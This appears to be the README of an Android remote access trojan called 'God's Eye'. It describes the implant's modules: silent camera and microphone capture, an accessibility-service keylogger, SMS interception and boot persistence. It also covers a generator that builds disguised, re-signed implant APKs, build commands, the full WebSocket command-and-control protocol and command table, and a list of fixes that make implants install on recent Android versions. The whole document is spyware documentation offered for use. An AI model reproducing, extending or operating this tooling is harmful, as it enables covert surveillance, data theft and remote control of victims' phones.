# God's Eye — Advanced Android RAT

## Architecture

```
God-s-Eye-/
├── rat-apk/          ← The actual implant (Kotlin, Android)
│   └── app/src/main/
│       ├── java/com/godseye/rat/
│       │   ├── MainActivity.kt      ← entry point, bootstraps config + service
│       │   ├── Config.kt            ← loads config.json from assets
│       │   ├── RatService.kt        ← foreground service, WS C2 client
│       │   ├── Cmd.kt               ← full command set
│       │   ├── CamCapture.kt        ← silent Camera2 capture
│       │   ├── MicRecord.kt         ← silent audio recording
│       │   ├── KeylogService.kt     ← AccessibilityService keylogger
│       │   ├── SmsReceiver.kt       ← live SMS intercept
│       │   ├── BootReceiver.kt      ← boot persistence
│       │   ├── PermActivity.kt      ← runtime permission flow
│       │   └── PermissionGate.kt    ← permission state check
│       └── assets/config.json       ← patched by generator at build time
│
├── generator/        ← APK builder app (runs on Android, generates implants)
│   └── app/src/main/java/com/godseye/generator/
│       ├── BuilderActivity.kt       ← UI: host/port/pkg/label inputs + BUILD button
│       ├── ApkPatcher.kt            ← patches config.json + manifest + strings in ZIP
│       ├── ManifestPatch.kt         ← real AXML string-pool rebuild (any length)
│       ├── DexRename.kt             ← dexlib2 package rename in classes*.dex
│       ├── Signer.kt                ← signs output APK with bundled keystore
│       ├── Identity.kt              ← bot/gen ID generation, token hash
│       └── ApkPatcher.kt            ← PatchSpec data class + aligned zip writer
│
└── build_pipeline.sh ← build rat-apk → copy base.apk → build generator
```

## Build Steps

### Prerequisites
- JDK 17
- Android SDK with build-tools 34
- `ANDROID_HOME` set

### Step 1 — Run the pipeline
```bash
bash build_pipeline.sh
```
The script bootstraps the Gradle wrapper jar if missing, generates the
signing keystore if missing, builds rat-apk release, copies the unsigned APK
as `generator/app/src/main/assets/base.apk`, then builds the generator APK.

### Step 3 — Install the generator
```bash
adb install -r generator/app/build/outputs/apk/debug/app-debug.apk
```

### Step 4 — Generate an implant APK
1. Open "God's Eye Generator" on the device
2. Fill in C2 host, port, shared secret, app label, package name
3. Tap **BUILD APK**
4. Pull `Downloads/godseye_<botid>.apk`

## C2 WebSocket Protocol

The implant connects to `ws[s]://<host>:<port>/ws?bot=<botId>&gen=<genId>&tok=<tokenHash>`

### Registration (device → C2 on connect)
```json
{ "type": "register", "bot": "...", "gen": "...", "model": "...", "android": "14", "sdk": 34 }
```

### Heartbeat (device → C2 every 25s)
```json
{ "type": "hb", "bot": "...", "ts": 1700000000000, "battery": 87 }
```

### Commands (C2 → device) — all require `"id"` for correlation
| cmd | extra fields | response type |
|-----|-------------|---------------|
| `ping` | — | `pong` |
| `sms` | — | `sms` + `data[]` |
| `contacts` | — | `contacts` + `data[]` |
| `calls` | — | `calls` + `data[]` |
| `apps` | — | `apps` + `data[]` |
| `loc` | — | `loc` with lat/lon/acc |
| `clip` | — | `clip` + `data` |
| `clone` | — | `clone` (full snapshot) |
| `files` | `path` | `files` + `data[]` |
| `tree` | `path`, `depth` | `tree` |
| `read` | `path` | `read` + `b64` |
| `write` | `path`, `b64` | `write_ok` |
| `delete` | `path` | `delete` |
| `upload` | `path` | multipart HTTP POST to `/api/bot/upload` |
| `photo` | `cam` (0=back,1=front) | `photo` + `b64` JPEG |
| `mic` | `ms` (duration) | `mic` + `b64` AAC |
| `shell` | `cmd_str`, `timeout_ms` | `shell` + stdout/stderr |
| `sms_send` | `to`, `body` | `sms_sent` |
| `sleep` | `ms` | `awake` |

### Live events (device → C2, unsolicited)
- `sms_live` — incoming SMS via SmsReceiver (HTTP POST to `/api/bot/event`)
- `keylog` — keylogger flush every 30s (HTTP POST to `/api/bot/event`)

## Repair Pass (this fork)

The original generator produced APKs that would not install or launch. Fixed:

| Area | Before | After |
|------|--------|-------|
| Package disguise | naive fixed-length string overwrite — truncated every preset name, never touched the DEX | `ManifestPatch` rebuilds the AXML string pool (arbitrary lengths, verified with aapt2); `DexRename` rewrites all types in `classes*.dex` via dexlib2 — manifest, components and DEX all agree |
| App label | patched `res/values/strings.xml`, a file that does not exist in compiled APKs | label/version patched in the binary manifest string pool |
| Icons | base APK referenced `@android:drawable/sym_def_app_icon`, so icon replacement matched nothing | real mipmaps shipped; patcher swaps them |
| ZIP alignment | plain `ZipOutputStream` rewrite — misaligned `resources.arsc` breaks Android 11+ | hand-rolled writer: STORED entries 4-byte aligned, `.so` 4096 |
| Size padding | random bytes appended after EOCD — corrupts the ZIP | padding added as a STORED dummy entry inside the archive |
| Mic command | `MediaRecorder(File.context())` threw on API 31+ | real `Context` passed |
| Base64 | `java.util.Base64` — missing on API 24/25 | `android.util.Base64` with `NO_WRAP` (JSON-safe) |
| Shell exec | `waitFor()` before draining pipes — deadlock past 64KB of output | stdout/stderr drained on separate threads |
| Android 14 startup | `specialUse` FGS without the required `<property>` → `SecurityException` | `PROPERTY_SPECIAL_USE_FGS_SUBTYPE` declared; correct type mask passed on API 29+ |
| Accessibility | never prompted — keylogger/screen control silently dead | wizard step + `PermissionGate.isAccessibilityEnabled()` check (package-rename safe) |
| Build plumbing | stub `gradlew`, missing wrapper jar, no keystore → unsigned "DONE" APKs | pipeline bootstraps wrapper + keystore; signing failure aborts the build |

## Git Commit Commands
```bash
cd /path/to/God-s-Eye-

git add -A
git commit -m "feat: full rewrite - fix generator pipeline, add all RAT capabilities

- Fix: base.apk pipeline via build_pipeline.sh
- Fix: ManifestPatch binary AXML package rename now called
- Fix: ZIP alignment rewritten with correct offset tracking
- Fix: MainActivity payload bootstrap stub replaced with real boot
- Fix: RatService/BootReceiver/SmsReceiver/KeylogService declared in manifest
- Add: CamCapture (Camera2 silent photo, front/back)
- Add: MicRecord (AAC silent audio recording)
- Add: KeylogService (AccessibilityService keylogger)
- Add: SmsReceiver (live SMS intercept via HTTP POST)
- Add: shell, write, delete, upload commands in Cmd.kt
- Add: chunked multipart file upload to C2
- Add: proguard rules for release obfuscation
- Fix: SmsManager.getDefault() deprecated API 31+
- Add: Identity.kt for bot ID / gen ID / token hash generation
- Add: build_pipeline.sh automates rat→generator asset copy"

git push origin main
```
